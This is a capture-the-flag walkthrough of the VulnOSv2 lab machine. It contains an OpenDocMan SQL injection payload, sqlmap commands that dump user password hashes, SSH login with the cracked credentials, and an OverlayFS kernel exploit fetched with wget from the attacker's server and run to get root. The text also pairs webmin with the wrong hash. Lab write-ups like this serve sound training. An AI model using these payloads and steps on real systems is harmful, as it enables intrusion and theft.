# VulnOSv2 Walkthrough - by traj1kh0use 
###traj1kh0use@gmail.com

To begin VulnOSv2, I started by conducting an Nmap scan to get a lay of the land. I was running the virtual machine in VirtualBox. My host-only network DHCP server leased the VulnOSv2 victim VM an IP address of 192.168.56.104
    
    root@kali:~# nmap -sT -Pn -p- 192.168.56.104

    Starting Nmap 7.12 ( https://nmap.org ) at 2016-05-22 21:11 EDT
    Nmap scan report for 192.168.56.104
    Host is up (0.012s latency).
    Not shown: 65532 closed ports
    PORT     STATE SERVICE
    22/tcp   open  ssh
    80/tcp   open  http
    6667/tcp open  irc
    
    Nmap done: 1 IP address (1 host up) scanned in 3.08 seconds

With this information, I began my attack by enumerating linked and unlinked content. To enumerate content I used Dirbuster, having used the common.txt wordlist (In Kali: /usr/share/wordlists/dirb/common.txt). I was able to discover the web application seemed to be running the Drupal CMS by some of the directories and their contents. The results would be noted and saved for further analysis later. 

At this time I began browsing the web application. I followed the link on the main site page, which dropped my into the /jabc/ directory. Upon examination it was confirmed through Wappalyzer that this was indeed a Drupal site. 
While browsing the site, I browsed to what appeared to be without content at http://192.168.56.104/jabc/?q=node/7. Upon viewing the source page, I discovered the following lines of code:

    <p><span style="color:#000000">For security reasons, this section is hidden.</span></p>
    <p><span style="color:#000000">For a detailed view and documentation of our products, please visit our documentation platform at ****/jabcd0cs/**** on the server. Just login with guest/guest</span></p>

I also selected all content on the web page (Ctrl+A) and confirmed that the information was display, just hidden by the text color matching th background color in the body of the page (Ughh!).

I then browsed to the /jabcd0cs/ and kept going down th rabbit hole. I am greeted with a new page that indicated that the web application OpenDocMan is running. It is also indicated that the OpenDocMan version running is 1.2.7. A quick google search for any vulnerabilities associated with OpenDocMan v1.2.7 brings up a the following link:

    https://www.exploit-db.com/exploits/32075/

 One of the two vulnerabilities outlined on this page is a SQL Injection vulnerability. A proof of concept is provided as shown below:

    http://[host]/ajax_udf.php?q=1&add_value=odm_user%20UNION%20SELECT%201,version%28%29,3,4,5,6,7,8,9

I replaced the [host] in the exploit PoC with the URL of my vulnerable VM:

    http://192.168.56.104/jabcd0cs/ajax_udf.php?q=1&add_value=odm_user%20UNION%20SELECT%201,version%28%29,3,4,5,6,7,8,9

This vulnerability was proven to exist on the web application, as the web app returned both the MySQL version running (5.5.47) as well as all users within the odm_user table. The usernames enumerated were ****guest**** and ****webmin****. The ****webmin**** account is of interest, as it is probably the account that administers the OpenDocMan web application.

With a proven SQLi found, I turned to SQLMap to enumerate further database information. I utilized the -p option to specify the injection parameter. In this instance, it was 'add_value':

    root@kali:~# sqlmap -u "http://192.168.56.104/jabcd0cs/ajax_udf.php?q=1&add_value=odm_user" -p "add_value" --dbs
             _
     ___ ___| |_____ ___ ___  {1.0.5.0#dev}
    |_ -| . | |     | .'| . |
    |___|_  |_|_|_|_|__,|  _|
          |_|           |_|   http://sqlmap.org
    
    [!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program
    
    [*] starting at 22:00:49
    
    [22:00:49] [INFO] resuming back-end DBMS 'mysql' 
    [22:00:49] [INFO] testing connection to the target URL
    [22:00:49] [INFO] heuristics detected web page charset 'ISO-8859-2'
    sqlmap resumed the following injection point(s) from stored session:
    ---
    Parameter: add_value (GET)
        Type: UNION query
        Title: MySQL UNION query (47) - 9 columns
        Payload: q=1&add_value=odm_user UNION ALL SELECT CONCAT(0x7171626b71,0x614254776842506f534749434a704b626a7478676f677365464674535455726a6f6356645778624e,0x7170787071),47,47,47,47,47,47,47,47#
    ---
    [22:00:49] [INFO] the back-end DBMS is MySQL
    web server operating system: Linux Ubuntu
    web application technology: Apache 2.4.7, PHP 5.5.9
    back-end DBMS: MySQL 5
    [22:00:49] [INFO] fetching database names
    available databases [6]:
    [*] drupal7
    [*] information_schema
    [*] jabcd0cs
    [*] mysql
    [*] performance_schema
    [*] phpmyadmin
    
    [22:00:49] [INFO] fetched data logged to text files under '/root/.sqlmap/output/192.168.56.104'

I want to dig into the jabcd0cs database now:

    root@kali:~# sqlmap -u "http://192.168.56.104/jabcd0cs/ajax_udf.php?q=1&add_value=odm_user" -p "add_value" -D jabcd0cs --tables
             _
     ___ ___| |_____ ___ ___  {1.0.5.0#dev}
    |_ -| . | |     | .'| . |
    |___|_  |_|_|_|_|__,|  _|
          |_|           |_|   http://sqlmap.org
    
    [!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program
    
    [*] starting at 22:05:40
    
    [22:05:40] [INFO] resuming back-end DBMS 'mysql' 
    [22:05:40] [INFO] testing connection to the target URL
    [22:05:40] [INFO] heuristics detected web page charset 'ISO-8859-2'
    sqlmap resumed the following injection point(s) from stored session:
    ---
    Parameter: add_value (GET)
        Type: UNION query
        Title: MySQL UNION query (47) - 9 columns
        Payload: q=1&add_value=odm_user UNION ALL SELECT CONCAT(0x7171626b71,0x614254776842506f534749434a704b626a7478676f677365464674535455726a6f6356645778624e,0x7170787071),47,47,47,47,47,47,47,47#
    ---
    [22:05:40] [INFO] the back-end DBMS is MySQL
    web server operating system: Linux Ubuntu
    web application technology: Apache 2.4.7, PHP 5.5.9
    back-end DBMS: MySQL 5
    [22:05:40] [INFO] fetching tables for database: 'jabcd0cs'
    [22:05:40] [INFO] heuristics detected web page charset 'windows-1252'
    [22:05:40] [WARNING] reflective value(s) found and filtering out
    Database: jabcd0cs
    [15 tables]
    +-------------------+
    | odm_access_log    |
    | odm_admin         |
    | odm_category      |
    | odm_data          |
    | odm_department    |
    | odm_dept_perms    |
    | odm_dept_reviewer |
    | odm_filetypes     |
    | odm_log           |
    | odm_odmsys        |
    | odm_rights        |
    | odm_settings      |
    | odm_udf           |
    | odm_user          |
    | odm_user_perms    |
    +-------------------+
    
    [22:05:40] [INFO] fetched data logged to text files under '/root/.sqlmap/output/192.168.56.104'

And now to view the contents of the odm_user table:

    root@kali:~# sqlmap -u "http://192.168.56.104/jabcd0cs/ajax_udf.php?q=1&add_value=odm_user" -p "add_value" -D jabcd0cs -T odm_user --dump
             _
     ___ ___| |_____ ___ ___  {1.0.5.0#dev}
    |_ -| . | |     | .'| . |
    |___|_  |_|_|_|_|__,|  _|
          |_|           |_|   http://sqlmap.org
     
    [!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program
    
    [*] starting at 22:11:20
    
    [22:11:20] [INFO] resuming back-end DBMS 'mysql' 
    [22:11:20] [INFO] testing connection to the target URL
    [22:11:21] [INFO] heuristics detected web page charset 'ISO-8859-2'
    sqlmap resumed the following injection point(s) from stored session:
    ---
    Parameter: add_value (GET)
        Type: UNION query
        Title: MySQL UNION query (47) - 9 columns
        Payload: q=1&add_value=odm_user UNION ALL SELECT CONCAT(0x7171626b71,0x614254776842506f534749434a704b626a7478676f677365464674535455726a6f6356645778624e,0x7170787071),47,47,47,47,47,47,47,47#
    ---
    [22:11:21] [INFO] the back-end DBMS is MySQL
    web server operating system: Linux Ubuntu
    web application technology: Apache 2.4.7, PHP 5.5.9
    back-end DBMS: MySQL 5
    [22:11:21] [INFO] fetching columns for table 'odm_user' in database 'jabcd0cs'
    [22:11:21] [INFO] heuristics detected web page charset 'windows-1252'
    [22:11:21] [WARNING] reflective value(s) found and filtering out
    [22:11:21] [INFO] fetching entries for table 'odm_user' in database 'jabcd0cs'
    [22:11:21] [INFO] analyzing table dump for possible password hashes
    [22:11:21] [INFO] recognized possible password hashes in column 'password'
    
    do you want to crack them via a dictionary-based attack? [Y/n/q] n
    Database: jabcd0cs
    Table: odm_user
    [2 entries]
    +----+-------------+--------------------+----------+----------------------------------+-----------+------------+------------+---------------+
    | id | phone       | Email              | username | password                         | last_name | first_name | department | pw_reset_code |
    +----+-------------+--------------------+----------+----------------------------------+-----------+------------+------------+---------------+
    | 1  | 5555551212  | webmin@example.com | webmin   | b78aae356709f8c31118ea613980954b | min       | web        | 2          | <blank>       |
    | 2  | 555 5555555 | guest@example.com  | guest    | 084e0343a0486ff05530df6c705c8bb4 | guest     | guest      | 2          | NULL          |
    +----+-------------+--------------------+----------+----------------------------------+-----------+------------+------------+---------------+
    
    [22:11:34] [INFO] table 'jabcd0cs.odm_user' dumped to CSV file '/root/.sqlmap/output/192.168.56.104/dump/jabcd0cs/odm_user.csv'
    [22:11:34] [INFO] fetched data logged to text files under '/root/.sqlmap/output/192.168.56.104'
    
The password for the 'webmin' account was an MD5 hash: 084e0343a0486ff05530df6c705c8bb4. This was decrypted to reveal the following plain-text password: ****webmin1980****

One thing I try to do with enumerated credentials is attempt to log into the actual server with them. I tried to log into the server through SSH with the ****webmin:webmin1980**** credentials. This was successful. I noticed I was in an SH shell, so I ran ``python -c 'import pty;pty.spawn("/bin/bash")'`` to spawn a BASH shell.

    root@kali:~# ssh webmin@192.168.56.104
    The authenticity of host '192.168.56.104 (192.168.56.104)' can't be established.
    ECDSA key fingerprint is SHA256:nIyyJRPJMy1g6F5m8AIT7W//x6lj3ZqhUbYuvSafKeI.
    Are you sure you want to continue connecting (yes/no)? yes
    Warning: Permanently added '192.168.56.104' (ECDSA) to the list of known hosts.
    webmin@192.168.56.104's password: 
    Welcome to Ubuntu 14.04.4 LTS (GNU/Linux 3.13.0-24-generic i686)
    
      * Documentation:  https://help.ubuntu.com/
    
      System information as of Mon May 23 03:07:12 CEST 2016

      System load: 0.08              Memory usage: 2%   Processes:       63
      Usage of /:  5.7% of 29.91GB   Swap usage:   0%   Users logged in: 0
    
      Graph this data and manage this system at:
        https://landscape.canonical.com/
    
    Last login: Wed May  4 10:41:07 2016

    $ python -c 'import pty;pty.spawn("/bin/bash")'
    webmin@VulnOSv2:~$ 

With a valid system login, I began the enumeration process to escalate privileges. The very first command I ran in this process was ``uname -a``:

    webmin@VulnOSv2:~$ uname -a
    Linux VulnOSv2 3.13.0-24-generic #47-Ubuntu SMP Fri May 2 23:31:42 UTC 2014 i686 i686 i686 GNU/Linux
    webmin@VulnOSv2:~$

I conducted a quick google search to find any local privilege escalation exploits that might exist against this kernel version (3.13.0-24). The OverlayFS local root shell exploit was quickly discovered at the following location: https://www.exploit-db.com/exploits/37292/

I downloaded the C code to my Kali machine and started a webserver on port 80:

    root@kali:~/Downloads# wget https://www.exploit-db.com/download/37292
    --2016-05-22 22:39:52--  https://www.exploit-db.com/download/37292
    Resolving www.exploit-db.com (www.exploit-db.com)... 192.124.249.8
    Connecting to www.exploit-db.com (www.exploit-db.com)|192.124.249.8|:443... connected.
    HTTP request sent, awaiting response... 200 OK
    Length: 5123 (5.0K) [application/txt]
    Saving to: ‘37292’
    
    37292                100%[=====================>]   5.00K  --.-KB/s    in 0s      
    
    2016-05-22 22:39:52 (27.9 MB/s) - ‘37292’ saved [5123/5123]
    
    root@kali:~/Downloads# python -m SimpleHTTPServer 80
    Serving HTTP on 0.0.0.0 port 80 ...

I then downloaded the C code to my VulnOSv2 virtual machine, changed the extension to '.c' and compiled the code with GCC:

    webmin@VulnOSv2:~$ wget http://192.168.56.1/37292
    --2016-05-23 04:42:30--  http://192.168.56.1/37292
    Connecting to 192.168.56.1:80... connected.
    HTTP request sent, awaiting response... 200 OK
    Length: 5123 (5.0K) [application/octet-stream]
    Saving to: ‘37292’
    
    100%[======================================>] 5,123       --.-K/s   in 0s      
    
    2016-05-23 04:42:30 (160 MB/s) - ‘37292’ saved [5123/5123]
    
    webmin@VulnOSv2:~$ mv 37292 ofs.c
    webmin@VulnOSv2:~$ gcc ofs.c -o ofs

The next things to do were to run the exploit, spawn a BASH shell, and check my User ID:

    webmin@VulnOSv2:~$ ./ofs 
    spawning threads
    mount #1
    mount #2
    child threads done
    /etc/ld.so.preload created
    creating shared library
    # python -c 'import pty;pty.spawn("/bin/bash")'
    root@VulnOSv2:/home/webmin# 
    root@VulnOSv2:/home/webmin# id
    uid=0(root) gid=0(root) groups=0(root),1001(webmin)
    root@VulnOSv2:/home/webmin#

Now let's go get that flag and call it a day!

    root@VulnOSv2:/home/webmin# cd ~
    root@VulnOSv2:/root# ls -al
    total 36
    drwx------  3 root root 4096 May  4 19:37 .
    drwxr-xr-x 21 root root 4096 Apr  3 18:06 ..
    -rw-------  1 root root    9 May  4 19:37 .bash_history
    -rw-r--r--  1 root root 3106 Feb 20  2014 .bashrc
    drwx------  2 root root 4096 May  2 18:55 .cache
    -rw-r--r--  1 root root  140 Feb 20  2014 .profile
    -rw-------  1 root root    3 May  2 19:01 .psql_history
    -rw-------  1 root root  735 May  4 19:06 .viminfo
    -rw-r--r--  1 root root  165 May  4 19:06 flag.txt
    root@VulnOSv2:/root# cat flag.txt 
    Hello and welcome.
    You successfully compromised the company "JABC" and the server completely !!
    Congratulations !!!
    Hope you enjoyed it.
    
    What do you think of A.I.?
    root@VulnOSv2:/root#

That's about it. Hope you enjoyed! 

